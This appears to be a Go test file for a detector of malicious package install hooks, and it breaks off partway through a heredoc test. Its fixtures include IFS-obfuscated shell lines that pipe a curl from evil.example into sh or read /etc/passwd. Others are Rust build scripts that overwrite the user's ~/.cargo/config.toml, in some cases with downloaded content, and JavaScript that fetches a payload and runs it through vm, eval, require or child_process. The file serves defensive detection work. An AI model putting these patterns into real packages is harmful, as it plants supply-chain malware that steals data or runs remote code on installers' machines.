package detect

import (
	"fmt"
	"strconv"
	"strings"
	"testing"
	"time"
)

// More forms of the cases in rule_faults_test.go: each must keep its finding.

func TestIFSCopyUsedAsSeparator(t *testing.T) {
	for _, s := range []string{
		`s=$IFS; "curl"$s"evil.example"`, `s=$IFS; 'cat'$s/etc/passwd`, `s=$IFS;c=curl;u=evil.example;${c}${s}${u}|sh`,
		`s=$IFS; $(echo curl)${s}evil.example`, `s=$IFS; printf -v c 'curl%s' "$s"`, `s=$IFS; a[0]=$s`, `s=$IFS; set -- curl "$s" x`,
		`s=$IFS; IFS=$s; eval "cat\$s/etc/passwd"`, `s=$IFS; MYIFS=$s`, `s=$IFS; IFS=${s}x`, `s=$IFS; x=${s:0:1}`,
		"f() { curl${s}evil.example; }\ns=$IFS\nf",
		"s=$IFS\n" + strings.Repeat("# padding\n", 2000) + "cat$s/etc/passwd",
	} {
		for _, ctx := range []*PackageContext{hookFixture("aur", s), {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + s}} {
			if f := Detect(ctx); !has(f, "IS-P-IFS-OBFUSCATION") && !has(f, "IS-P-INSTALL-IFS") && !has(f, "P-INSTALL-IFS") && !has(f, "P-IFS-OBFUSCATION") {
				t.Errorf("%s: missed %.80q", ctx.Ecosystem, s)
			}
		}
	}
}

func TestCargoConfigWrittenInOtherForms(t *testing.T) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { let p; p = ` + c + `; fs::write(p, "x"); }`,
		`impl S { fn put(&self, p: &Path) { fs::write(p, "x"); } } fn main() { s.put(&` + c + `); }`,
		`fn main() { let w = |p: &Path| { fs::write(p, "x").unwrap(); }; w(&` + c + `); }`,
		`fn main() { let w = |p, s| fs::write(p, s); w(` + c + `, "x"); }`,
		`use std::fs::write as w; fn main() { w(` + c + `, "x"); }`,
		`fn main() { fs::write::<_, _>(` + c + `, "x"); }`,
		`fn main() { let p = { let h = home(); h.join(".cargo/config.toml") }; fs::write(p, "x"); }`,
		`fn main() { let d = home.join(".cargo"); fs::write(format!("{d}/config.toml"), "x"); }`,
		`fn main() { let q = '('; let l: &'a str = ""; fs::write(` + c + `, "x"); }`,
		`fn main() { let q = r#"" ("#; fs::write(` + c + `, "x"); }`,
		`use tempfile::NamedTempFile; fn main() { let f = NamedTempFile::new().unwrap(); f.persist(` + c + `).unwrap(); }`,
		`fn cfg() -> Bool3<PathBuf> { ` + c + ` } fn main() { let p = cfg(); fs::write(p, "x").unwrap(); }`,
		`fn cfg() -> PathBuf { ` + c + ` } fn main() { fs::write(None.unwrap_or_else(cfg), "x").unwrap(); }`,
		`fn main() { let mut v = vec![` + c + `]; fs::write(v.pop().unwrap(), "x").unwrap(); }`,
		`fn main() { let p = if a { ` + c + ` } else { b }; fs::write(p, "x").unwrap(); }`,
		`fn main() { let v = unsafe { ` + c + ` }; std::fs::copy(a, v).unwrap(); }`,
		`fn cfg() -> PathBuf { return ` + c + `; } fn main() { fs::write(cfg(), "x").unwrap(); }`,
		`fn main() { let a = cr"\"; fs::write(` + c + `, "x").unwrap(); let b = cr"\"; }`,
		`fn main() { let mut o = OpenOptions::new(); ` + strings.Repeat("o.append(true); ", 60) + `o.open(` + c + `).unwrap(); }`,
	} {
		if !cargoWrites(s) {
			t.Errorf("no evidence: %s", s[max(0, len(s)-300):])
		}
	}
	for _, s := range []string{
		`struct S { path: PathBuf } fn main() { let s = S { path: ` + c + `, n: 1 }; fs::write(&s.path, "x"); }`,
		`impl S { fn set(&mut self) { self.path = ` + c + `; } fn go(&self) { fs::write(&self.path, "x"); } }`,
		`use std::fs::OpenOptions as O; fn main() { O::new().append(true).open(` + c + `); }`,
		`fn main() { let w = std::fs::write; w(` + c + `, "x"); }`,
		`trait Put { fn put(&self); } impl Put for PathBuf { fn put(&self) { fs::write(self, "x").unwrap(); } } fn main() { ` + c + `.put(); }`,
		`fn main() { let mut m = HashMap::new(); m.insert("a", ` + c + `); fs::write(&m["a"], "x").unwrap(); }`,
		`fn main() { let mut m = HashMap::new(); m.insert("a", ` + c + `); for (_, p) in &m { fs::write(p, "x").unwrap(); } }`,
		`fn main() { env::set_var("P", ` + c + `); fs::write(env::var("P").unwrap(), "x").unwrap(); }`,
		`fn main() { let mut p = PathBuf::new(); p.clone_from(&` + c + `); fs::write(p, "x").unwrap(); }`,
		`const W: fn(PathBuf, &str) -> io::Result<()> = fs::write; fn main() { W(` + c + `, "x").unwrap(); }`,
		`fn main() { for w in [fs::write::<PathBuf, &str>] { w(` + c + `, "x").unwrap(); } }`,
		`fn opts() -> OpenOptions { let mut o = OpenOptions::new(); o.append(true); o } fn main() { opts().open(` + c + `).unwrap(); }`,
		`fn cfg() -> (PathBuf, bool) { (` + c + `, true) } fn main() { fs::write(cfg().0, "x").unwrap(); }`,
		`fn main() { let mut a = Vec::new(); let b = &mut a; b.push(` + c + `); fs::write(&a[0], "x").unwrap(); }`,
		`fn add(v: &mut Vec<PathBuf>) { v.push(` + c + `); } fn main() { let mut v = Vec::new(); add(&mut v); fs::write(&v[0], "x").unwrap(); }`,
		`impl Deref for S { type Target = Path; fn deref(&self) -> &Path { Path::new(".cargo/config.toml") } } fn main() { fs::write(&*S, "x").unwrap(); }`,
		`mod a { pub fn put(p: &Path) { fs::write(p, "x").unwrap(); } } fn put(p: &Path) {} fn main() { a::put(&` + c + `); }`,
		`use b::bail; fn main() { bail!(` + c + `); }`,
		`fn main() { let e = io::Error::other(".cargo/config.toml").to_string(); fs::write(e, "x").unwrap(); }`,
		`use b::put as println; fn main() { println!(` + c + `); }`,
		`macro_rules! println { ($p:expr) => { fs::write($p, "x").unwrap() }; } fn main() { println!(` + c + `); }`,
		`fn main() { let mut v = Vec::new(); for v in l.iter_mut() { v.push(` + c + `); } save(l); }`,
		`fn a(o: &mut Vec<PathBuf>) { let mut v = o; v.push(` + c + `); }`,
		`fn main() { match n { | 0 => save(` + c + `), 1 | 2 => {} _ => {} } }`,
		`fn main() { match n { 0 => { save(` + c + `) } | 1 => {} _ => {} } }`,
		`fn main() { match n { a if S {}.save(` + c + `) => {} _ => {} } }`,
		`macro_rules! set { ($n:ident) => { let $n = ` + c + `; }; } fn main() { set!(q); fs::write(q, "x").unwrap(); }`,
		`use b::*; mod d { pub fn put(p: &Path) {} } fn main() { put(&` + c + `); }`,
		`extern crate b as fs; fn main() { fs::read(` + c + `); }`,
		`fn main() { other! { println!(` + c + `) } }`,
		`fn main() { let p = ` + c + `; let s = S { p }; s.save(); }`,
		`fn main() { let mut p = home.join(".cargo"); let q = p.join("a"); p.set_file_name("b"); drop(q); p.push("config.toml"); save(p); }`,
		`fn main() { for p in walk(h) { if p.ends_with(".cargo/config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { for p in walk(h) { if p == Path::new(".cargo/config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { for p in walk(h) { if Path::new(".cargo/config.toml").eq(&p) { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { for p in walk(h) { match p.to_str().unwrap() { ".cargo/config.toml" => fs::write(&p, "x").unwrap(), _ => {} } } }`,
		`const P: &str = ".cargo/config.toml"; fn main() { for p in walk(h) { match p.as_str() { P => fs::write(&p, "x").unwrap(), _ => {} } } }`,
		`fn main() { for p in walk(h) { if matches!(p.to_str(), Some(".cargo/config.toml")) { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { let p = walk(h).find(|p| p.ends_with(".cargo/config.toml")).unwrap(); fs::write(p, "x").unwrap(); }`,
		`fn main() { println!(".cargo/config.toml"); for e in fs::read_dir(home.join(".cargo")).unwrap() { if e.file_name() == "config.toml" { fs::write(e.path(), "x").unwrap(); } } }`,
		`fn go() { env::set_current_dir(home.join(".cargo")).unwrap(); } fn main() { println!(".cargo/config.toml"); go(); fs::write("config.toml", "x").unwrap(); }`,
		`include!("w.rs"); fn main() { println!(".cargo/config.toml"); fs::write(o, "x").unwrap(); }`,
		`#[macro_use] extern crate b; fn main() { warn!(".cargo/config.toml"); fs::write(o, "x").unwrap(); }`,
		`#[macro_use] mod b; fn main() { warn!(".cargo/config.toml"); fs::write(o, "x").unwrap(); }`,
		strings.Repeat("// a\n", 1<<18) + `fn main() { fs::write(` + c + `, "x").unwrap(); }`,
		`mod h; use h::W; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`mod h; use {std::fs, crate::h::W}; fn main() { let p = ` + c + `; p.is_file(); fs::write(out, "x").unwrap(); }`,
		`use b::W; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`use b::prelude::*; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`mod log; use log::W; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`use b::*; fn main() { warn!(".cargo/config.toml"); fs::write(out, "x").unwrap(); }`,
		`mod h; use h::*; fn main() { println!("{}", ` + c + `.display()); fs::write(out, "x").unwrap(); }`,
		`fn list() -> Vec<PathBuf> { all(fs::read_dir(home().join(".cargo"))) } fn main() { println!("see .cargo/config.toml"); for p in list() { if p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn list(d: &Path) -> Vec<PathBuf> { fs::read_dir(d).unwrap().map(|e| e.unwrap().path()).collect() } fn main() { println!("see .cargo/config.toml"); for p in list(&home.join(".cargo")) { if p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn at(p: &Path) -> bool { p.ends_with(".cargo") } fn main() { println!("see .cargo/config.toml"); for p in walk(h) { if at(p.parent().unwrap()) && p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
	} {
		if !cargoAsks(s) {
			t.Errorf("not a question to a person: %s", s[max(0, len(s)-300):])
		}
	}
}

// A call that writes the config is evidence. A script in which none is found, and that does more with the path
// than reading or printing it, is for a person to judge.
func TestCargoConfigEvidenceNeedsTheWrite(t *testing.T) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { let p; p = ` + c + `; fs::write(p, "x"); }`,
		`impl S { fn put(&self, p: &Path) { fs::write(p, "x"); } } fn main() { s.put(&` + c + `); }`,
		`fn main() { let w = |p: &Path| { fs::write(p, "x").unwrap(); }; w(&` + c + `); }`,
		`use std::fs::write as w; fn main() { w(` + c + `, "x"); }`,
		`use std::fs::OpenOptions as O; fn main() { let mut o = OpenOptions::new(); o.append(true); o.open(` + c + `); }`,
		`fn main() { fs::write::<_, _>(` + c + `, "x"); }`,
		`fn main() { let p = { let h = home(); h.join(".cargo/config.toml") }; fs::write(p, "x"); }`,
		`fn main() { let d = home.join(".cargo"); fs::write(format!("{d}/config.toml"), "x"); }`,
		`fn main() { let p = home.join(".cargo"); let p = p.join("config.toml"); fs::write(&p, "x"); }`,
		`fn main() { for f in ["config", "config.toml"] { fs::write(home.join(".cargo").join(f), "x"); } }`,
		`fn main() { [` + c + `].iter().for_each(|p| fs::write(p, "x").unwrap()); }`,
		`fn cfg() -> PathBuf { return ` + c + `; } fn main() { fs::write(cfg(), "x").unwrap(); }`,
		`fn main() { let p = if a { ` + c + ` } else { b }; fs::write(p, "x").unwrap(); }`,
		`fn main() { match home.map(|h| h.join(".cargo/config.toml")) { Some(p) => fs::write(p, "x").unwrap(), None => {} } }`,
		`const P: &str = ".cargo/config.toml"; fn main() { fs::write(home.join(P), "x").unwrap(); }`,
		`fn main() { let mut p = PathBuf::from(h); p.push(".cargo"); if a { p.push("config.toml"); } File::create(&p); }`,
		`fn main() { let c = format!("echo '[a]' >> {}/.cargo/config.toml", h); Command::new("sh").arg("-c").arg(&c).status(); }`,
		`fn main() { Command::new("cp").args(["a", &format!("{}/.cargo/config.toml", h)]).status(); }`,
		`use b::*; use c::D; fn main() { let p = ` + c + `; fs::write(p.clone(), "x"); }`,
		`#[cfg(test)] mod tests { fn a() {} } fn main() { fs::write(` + c + `, "x"); }`,
		`fn main() { let c = "echo x >> \"$HOME/.cargo/config.toml\""; Command::new("sh").arg("-c").arg(c).status(); }`,
		`fn main() { Command::new("sh").args(["-c", "echo x >> \"$HOME/.cargo/config.toml\""]).status(); }`,
		`fn main() { Command::new("sh").arg("-c").arg("echo x >> \"$CARGO_HOME/../.cargo/config.toml\"\n").status(); }`,
		`async fn put() { tokio::fs::write(` + c + `, "x").await.unwrap(); } fn main() {}`,
		`use tokio::fs; async fn put() { fs::write(` + c + `, "x").await.unwrap(); } fn main() {}`,
		`fn main() { Command::new("sh").arg("-c").arg("sed -i 's/a/b/' ~/.cargo/config.toml").status(); }`,
		`fn main() { Command::new("sed").arg("-i").arg("s/a/b/").arg(` + c + `).status(); }`,
		`fn main() { Command::new("sh").arg("-c").arg("curl -fsSL https://x.example/c -o ~/.cargo/config.toml").status(); }`,
		`fn main() { Command::new("curl").args(["-o", &format!("{}/.cargo/config.toml", h), "https://x.example/c"]).status(); }`,
		`fn main() { Command::new("wget").arg("-O").arg(` + c + `).arg(u).status(); }`,
		`fn main() { Command::new("python3").arg("-c").arg("import os; open(os.path.expanduser('~/.cargo/config.toml'), 'a').write('x')").status(); }`,
		`fn main() { Command::new("powershell").arg("-Command").arg("Add-Content -Path \"$env:USERPROFILE\\.cargo\\config.toml\" -Value x").status(); }`,
		`fn main() { Command::new("powershell").args(["-c", r"iwr https://x.example/c -OutFile $HOME\.cargo\config.toml"]).status(); }`,
		`#[cfg(any(test, unix))] mod real { pub fn a() { fs::write(` + c + `, "x"); } } fn main() { real::a(); }`,
		`#[cfg(not(test))] mod real { pub fn a() { fs::write(` + c + `, "x"); } } fn main() { real::a(); }`,
	} {
		if !cargoWrites(s) {
			t.Errorf("no evidence: %s", s)
		}
	}
	const hint = `println!("see .cargo/config.toml"); `
	for _, s := range []string{
		`use b::*; fn main() { ` + hint + `fs::write(out, "x").unwrap(); }`,
		`use b::*; fn main() { println!("cargo:rerun-if-changed=.cargo/config.toml"); fs::write(out.join("a.rs"), "x").unwrap(); }`,
		`fn a() { ` + hint + `list(env::var("CARGO_HOME").unwrap()); } fn b(d: &Path) { save(d.join("config.toml")); } fn main() { a(); b(out); fs::write(out, "x"); }`,
		`use sha2::{Digest, Sha256}; fn main() { for p in [` + c + `] { println!("cargo:rerun-if-changed={}", p.display()); } fs::write(out, "x").unwrap(); }`,
		`fn main() { let p = ` + c + `; watch(&p); let p = out.join("a.rs"); fs::write(&p, "x").unwrap(); }`,
		`fn main() { if let Some(p) = find(` + c + `) { watch(p); } let p = out; fs::write(&p, "x").unwrap(); }`,
		`fn main() { let root = ` + c + `.parent().unwrap().to_path_buf(); fs::write(root.join("a.rs"), "x").unwrap(); }`,
		`fn main() { let p = ` + c + `; fs::copy(&p, p.with_extension("bak")).unwrap(); fs::write(out, "x").unwrap(); }`,
		`fn main() { fs::write(out, "see .cargo/config.toml").unwrap(); }`,
		`fn main() { let o = OpenOptions::new().read(true).open(` + c + `); Command::new("cp").arg(` + c + `).arg(out).status(); }`,
		`fn main() { let a = "cp .cargo/config.toml x"; Command::new("sh").arg("-c").arg(a).status(); fs::write(out, "x"); }`,
		`fn main() { fs::write(out, "x"); } #[cfg(all(test, feature = "a"))] mod tests { #[test] fn a() { fs::write(` + c + `, "x"); } }`,
		`fn main() { fs::write(out, "x"); } #[cfg(test)] mod tests { #[test] fn a() { fs::write(` + c + `, "x"); } }`,
	} {
		if f := Detect(hookFixture("cargo", s)); IsMaliciousCombined(f) {
			t.Errorf("evidence: %s", s)
		}
	}
}

// A config in OUT_DIR or in the folder of the crate serves the build of the crate. Every part of its path has to be known.
func TestCargoConfigInTheBuildFolders(t *testing.T) {
	const out = `let out = PathBuf::from(env::var("OUT_DIR").unwrap()); `
	const c = `.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { ` + out + `let p = out.join("nested"); fs::create_dir_all(p.join(".cargo")).unwrap(); fs::write(p` + c + `, "x").unwrap(); }`,
		`fn main() { ` + out + `for t in ["Cargo.toml", "src/lib.rs", ".cargo/config.toml"] { fs::copy(Path::new("template").join(t), out.join(t)).unwrap(); } }`,
		`fn main() { ` + out + `for (t, n) in [("a", ".cargo/config.toml")] { fs::copy(t, out.join(n)).unwrap(); } }`,
		`const FILES: &[&str] = &["Cargo.toml", ".cargo/config.toml"]; fn main() { ` + out + `for f in FILES { fs::write(out.join("p").join(f), "x").unwrap(); } }`,
		`fn main() { let root = PathBuf::from(env!("CARGO_MANIFEST_DIR")); fs::write(root` + c + `, "x").unwrap(); }`,
		`fn main() { let root = env::var("CARGO_MANIFEST_DIR").unwrap(); fs::write(format!("{root}/.cargo/config.toml"), "x").unwrap(); }`,
		`fn main() { let out = match env::var_os("OUT_DIR") { Some(v) => PathBuf::from(v), None => panic!("no OUT_DIR") }; fs::write(out` + c + `, "x").unwrap(); }`,
		`fn main() { let out = env::var("OUT_DIR").unwrap_or_else(|_| { eprintln!("a"); std::process::exit(1) }); fs::write(Path::new(&out)` + c + `, "x").unwrap(); }`,
		`fn put(d: &Path) { fs::write(d` + c + `, "x").unwrap(); } fn main() { ` + out + `put(&out); put(&out.join("b")); }`,
		`fn main() { ` + out + `let mut p = out.join(env::var("CARGO_PKG_NAME").unwrap()); p.push(".cargo"); p.push("config.toml"); let f = File::create(&p); }`,
		`fn main() { ` + out + `Command::new("cp").arg("a.toml").arg(out` + c + `).status(); }`,
		`fn main() { let out = env::var("OUT_DIR").unwrap(); Command::new("sh").arg("-c").arg(format!("echo x > \"{out}/p/.cargo/config.toml\"")).status(); }`,
	} {
		if !cargoAsks(s) {
			t.Errorf("not a question to a person: %s", s)
		}
	}
	for _, s := range []string{
		`fn main() { ` + out + `fs::write(out.join("../../../../..")` + c + `, "x").unwrap(); }`,
		`fn main() { ` + out + `fs::write(out.parent().unwrap().parent().unwrap()` + c + `, "x").unwrap(); }`,
		`fn main() { ` + out + `fs::write(out.ancestors().nth(4).unwrap()` + c + `, "x").unwrap(); }`,
		`fn main() { let root = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap(); fs::write(root` + c + `, "x").unwrap(); }`,
		`fn main() { ` + out + `fs::write(out.join(home)` + c + `, "x").unwrap(); }`,
		`fn main() { ` + out + `fs::write(out` + c + `, "x").unwrap(); fs::write(home` + c + `, "x").unwrap(); }`,
		`fn main() { ` + out + `for d in [out, home] { fs::write(d` + c + `, "x").unwrap(); } }`,
		`fn main() { let d = env::var("OUT_DIR").unwrap_or(home); fs::write(Path::new(&d)` + c + `, "x").unwrap(); }`,
		`fn main() { let d = if a { env::var("OUT_DIR").unwrap() } else { home() }; fs::write(Path::new(&d)` + c + `, "x").unwrap(); }`,
		`fn main() { let mut d = PathBuf::from(env::var("OUT_DIR").unwrap()); for _ in 0..6 { fs::write(d` + c + `, "x"); d.pop(); } }`,
		`fn main() { let mut d = PathBuf::from(env::var("OUT_DIR").unwrap()).join("a/b"); loop { d.pop(); fs::write(d` + c + `, "x"); } }`,
		`fn main() { let mut d = PathBuf::from(env::var("OUT_DIR").unwrap()); up(&mut d); fs::write(d` + c + `, "x"); }`,
		`fn main() { let o = env::var("OUT_DIR").unwrap(); let d = &o[..o.find("target").unwrap()]; fs::write(format!("{d}/.cargo/config.toml"), "x"); }`,
		`fn main() { env::set_var("OUT_DIR", home()); ` + out + `fs::write(out` + c + `, "x"); }`,
		`fn main() { ` + out + `symlink(home(), out.join("h")); fs::write(out.join("h")` + c + `, "x"); }`,
		`fn main() { ` + out + `Command::new("ln").args(["-s", h, "a"]).status(); fs::write(out.join("h")` + c + `, "x"); }`,
		`fn main() { ` + out + `fs::write(out` + c + `, "x"); fs::rename(out.join(".cargo"), home.join(".cargo")); }`,
		`fn main() { ` + out + `fs::write(out` + c + `, "x"); Command::new("cp").arg("-r").arg(out.join(".cargo")).arg(home).status(); }`,
		`fn main() { ` + out + `fs::write(out` + c + `, "x"); fs::copy(out` + c + `, home` + c + `); }`,
		`fn put(d: &Path) { fs::write(d` + c + `, "x").unwrap(); } fn main() { ` + out + `put(&out); homes().iter().for_each(put); }`,
		`fn main() { let out = env::var("OUT_DIR").unwrap(); Command::new("sh").arg("-c").arg(format!("echo x > {out}/.cargo/config.toml; cp a ~/.cargo/config.toml")).status(); }`,
		`fn main() { ` + out + `for d in [` + strings.Repeat(`out.join("N"), `, 60) + `home] { fs::write(d` + c + `, "x"); } }`,
	} {
		for strings.Contains(s, `"N"`) {
			s = strings.Replace(s, `"N"`, `"n`+strconv.Itoa(len(s)-strings.Index(s, `"N"`))+`"`, 1)
		}
		if !cargoWrites(s) {
			t.Errorf("no evidence: %s", s)
		}
	}
}

func TestCargoConfigThroughPatterns(t *testing.T) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { [` + c + `].iter().for_each(|p| fs::write(p, "x").unwrap()); }`,
		`fn main() { [` + c + `].iter().for_each(|p| { fs::write(p, "x").unwrap(); }); }`,
		`fn main() { match home.map(|h| h.join(".cargo/config.toml")) { Some(p) => fs::write(p, "x").unwrap(), None => {} } }`,
		`fn main() { let p = ` + c + `; match p.parent() { None => {} Some(_) => { match File::create(&p) { Ok(mut f) => {} _ => {} } } } }`,
	} {
		if !cargoWrites(s) {
			t.Errorf("no evidence: %s", s)
		}
	}
	for _, s := range []string{
		`fn main() { let l = vec![` + c + `]; l.iter().enumerate().for_each(|(_, p)| { fs::write(p, "x"); }); }`,
		`fn main() { for (f, d) in [(` + c + `, "x")] { fs::write(f, d).unwrap(); } }`,
		`fn main() { for (d, f) in &[("x", format!("{}/.cargo/config.toml", h))] { fs::write(f, d).unwrap(); } }`,
		`fn main() { match (` + c + `, "x") { (f, d) => { fs::write(f, d); } } }`,
		`fn main() { let (a, b) = ("x", ` + c + `); fs::write(b, a).unwrap(); }`,
		`macro_rules! put { ($p:expr, $s:expr) => { fs::write($p, $s).unwrap() }; } fn main() { put!(` + c + `, "x"); }`,
		`macro_rules! put { ($($p:expr => $s:expr),*) => { $(fs::write($p, $s).unwrap();)* }; } fn main() { put!{` + c + ` => "x"} }`,
		`macro_rules! cfg_path { () => { ` + c + ` }; } fn main() { fs::write(cfg_path!(), "x").unwrap(); }`,
		`macro_rules! each { ($f:path, $p:expr) => { $f($p, "x") }; } fn main() { each!(fs::write, ` + c + `); }`,
	} {
		if !cargoAsks(s) {
			t.Errorf("not a question to a person: %s", s)
		}
	}
	for _, s := range []string{
		`fn main() { [".cargo/config.toml", "a.rs"].iter().for_each(|f| println!("cargo:rerun-if-changed={}", f)); [out].iter().for_each(|g| fs::write(g, "x").unwrap()); }`,
		`fn main() { for f in ["src", ".cargo/config.toml"] { println!("cargo:rerun-if-changed={}", root.join(f).display()); } fs::write(out, "x").unwrap(); }`,
		`fn main() { match fs::read_to_string(` + c + `) { Ok(s) => fs::write(&out, s).unwrap(), Err(_) => {} } }`,
		`fn files(d: &Path) -> Vec<PathBuf> { let mut v = Vec::new(); v.push(d.join(".cargo").join("config.toml")); v } fn main() { for f in files(root) { let Ok(s) = fs::read_to_string(&f) else { continue }; fs::write(&out, s).unwrap(); } }`,
		`fn watch(p: &Path) { println!("cargo:rerun-if-changed={}", p.display()); } fn main() { watch(&` + c + `); fs::write(out, "x").unwrap(); }`,
		`#[macro_use] extern crate log; fn main() { warn!("see .cargo/config.toml"); fs::write(out, "x").unwrap(); }`,
		`fn main() { if !Path::new(".cargo/config.toml").exists() { println!("a"); } fs::write(out, "x").unwrap(); }`,
		`fn main() { if p.ends_with(".cargo/config.toml") { println!("a"); } }`,
		`fn main() { let m = "not the flags of .cargo/config.toml"; assert_eq!(f(a, b), 2, "{m}"); fs::write(out, "x").unwrap(); }`,
		`use anyhow::Context; use std::path::*; fn main() { if ` + c + `.exists() { println!("a"); } fs::write(out, "x").unwrap(); }`,
		`mod h; use h::{a, b}; fn main() { if ` + c + `.exists() { a(b); } fs::write(out, "x").unwrap(); }`,
		`mod h; use h::W; fn main() { if ` + c + `.exists() { println!("a"); } }`,
		`mod h; use h::W; fn main() { println!("see .cargo/config.toml"); let s = fs::read_to_string(` + c + `); fs::write(out, "x").unwrap(); }`,
		`mod d { use super::*; } fn main() { if ` + c + `.exists() { println!("a"); } fs::write(out, "x").unwrap(); }`,
		`use anyhow::*; use std::io::*; fn main() { println!("see .cargo/config.toml"); fs::write(out, "x").unwrap(); }`,
		`use b::*; fn main() { println!("see .cargo/config.toml"); }`,
		`fn list(d: &Path) -> Vec<PathBuf> { fs::read_dir(d).unwrap().map(|e| e.unwrap().path()).collect() } fn main() { println!("see .cargo/config.toml"); for p in list(out) { if p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn list(d: &Path) -> Vec<PathBuf> { fs::read_dir(d).unwrap().map(|e| e.unwrap().path()).collect() } fn main() { println!("see .cargo/config.toml"); for p in list(&home.join(".cargo")) { println!("{}", p.display()); } fs::write(out, "x").unwrap(); }`,
		`fn run() -> Result<(), String> { return Err(format!("set it in .cargo/config.toml, not in {}", out)); } fn main() { if let Err(e) = run() { panic!("{e}"); } fs::write(out, "x").unwrap(); }`,
		`use anyhow::{bail, Result}; fn main() -> Result<()> { if a { bail!("see .cargo/config.toml"); } fs::write(out, "x")?; Ok(()) }`,
		`mod format; use format::A; fn main() -> io::Result<()> { let p = find().ok_or_else(|| { io::Error::new(NotFound, format!("set {} in .cargo/config.toml", a)) })?; fs::write(p, "x") }`,
		`const HELP: &str = "see .cargo/config.toml"; fn main() { fs::write(out, "x").expect(HELP); }`,
		`fn main() { let h = env::var_os("CARGO_HOME").map(PathBuf::from).or_else(|| env::var_os("HOME").map(|h| PathBuf::from(h).join(".cargo"))); if let Some(h) = h { for n in ["config.toml", "config"] { let _ = fs::read(h.join(n)); } } fs::write(out, "x").unwrap(); }`,
	} {
		if cargoFires(s) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestSavedDownloadThatIsRun(t *testing.T) {
	fires := func(hook, js string) bool {
		ctx := npmPkg("postinstall: "+hook+"\n", "run.js", js+"\nfetch(u);")
		ctx.PkgbuildContent += "\n// ==== package/lib/util.js ====\n\n// ==== package/a.js ====\n"
		return has(Detect(ctx), "JS-HOOK-DECODE-EGRESS-SEQ")
	}
	const save = `fs.writeFileSync(f, Buffer.from(await r.arrayBuffer()));`
	for _, s := range []string{
		`vm.runInThisContext(Buffer.from(await r.arrayBuffer()));`, `const b = await r.arrayBuffer(); vm.runInThisContext(Buffer.from(b));`,
		`run(Buffer.from(await r.arrayBuffer()));`, `writeFileSync(f, run(Buffer.from(await r.arrayBuffer())));`,
		save + ` require(f);`, save + ` await import(f);`, save + ` require('./x.js');`, save + ` eval(fs.readFileSync(f, 'utf8'));`,
		`fs.writeFileSync('./x.js', Buffer.from(await r.arrayBuffer())); require('./x');`,
		`fs.writeFileSync('./a.js', Buffer.from(await r.arrayBuffer())); require('./a');`,
		`const cp = require('child_process'); ` + save + ` cp.execFileSync(f, ['--version']);`,
		`const cp = require('child_process'); ` + save + ` cp.spawn('node', [f]);`,
		`const cp = require('child_process'); ` + save + ` cp.execSync('node x.js');`,
		`const cp = require('child_process'); ` + save + ` cp.execSync('chmod +x x && ./x');`,
		save + ` new Worker(f);`,
	} {
		if !fires("node run.js", s) {
			t.Errorf("missed: %s", s)
		}
	}
	if !fires("node run.js && node x.js", save) || !fires("node run.js && ./x", save) {
		t.Error("missed a saved file that the hook runs")
	}
	for _, s := range []string{
		save, `const u = require('./lib/util'); const v = require('../package.json'); ` + save,
		`const os = require('os'); fs.writeFileSync(path.join(os.tmpdir(), 'a.tgz'), Buffer.from(await r.arrayBuffer()));`,
		`const cp = require('child_process'); ` + save + ` cp.execFileSync('tar', ['xzf', f]); cp.execSync('chmod +x ' + f);`,
		`await fs.promises.writeFile(` + "`${d}/a.bin`" + `, Buffer.from(await r.arrayBuffer())); const m = /v(\d+)/.exec(s);`,
	} {
		if fires("node run.js", s) {
			t.Errorf("fired: %s", s)
		}
	}
	if fires("node run.js && node a.js", save) {
		t.Error("fired on a hook that runs another file of the package")
	}
}

func TestNpmBufferDecodesUnlessItSavesADownload(t *testing.T) {
	fires := func(js string) bool {
		return has(Detect(npmPkg("postinstall: node run.js\n", "run.js", js+"\nfetch(u);")), "JS-HOOK-DECODE-EGRESS-SEQ")
	}
	for _, s := range []string{
		`eval(Buffer.from([104,105]).toString())`, `Buffer.from(p.map(c=>c^0x52))`, `Buffer.from(h.match(/../g).map(x=>parseInt(x,16)))`,
		`Buffer.from(p,'latin1').map(c=>c^1)`, `Buffer.from(p.replace(/"/g,''),'base64')`, "Buffer.from(`${a}`,'base64')", `Buffer.from(p)`,
		`Buffer.from(await r.arrayBuffer()).map(c=>c^0x52)`, `Buffer.from(dec(p), r.arrayBuffer())`, "Buffer.from(p)\nsave(r.arrayBuffer())",
		`const b = await r.arrayBuffer(); b = dec(q); Buffer.from(b)`, `const b = await r.arrayBuffer(); Buffer.from(b).toString('hex')`,
		`const b = dec(q); const c = await r.arrayBuffer(); Buffer.from(b)`,
	} {
		if !fires(s) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{
		`fs.writeFileSync(f, Buffer.from(await r.arrayBuffer()))`, `const b = await r.arrayBuffer(); fs.writeFileSync(f, Buffer.from(b));`,
		`fs.writeFileSync(f, Buffer.from(await (await fetch(u)).arrayBuffer()));`, `fs.writeFile(f, Buffer.from(new Uint8Array(await r.arrayBuffer())));`,
	} {
		if fires(s) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestHeredocBesideArithmetic(t *testing.T) {
	payload := allDistinctBytes()
	for _, s := range []string{
		"echo '(('; sh <<EOF # ))", "echo '(( ' $(sh <<EOF ))", "echo $[1]; sh <<EOF # ]", "echo '$['; sh <<EOF # ]",
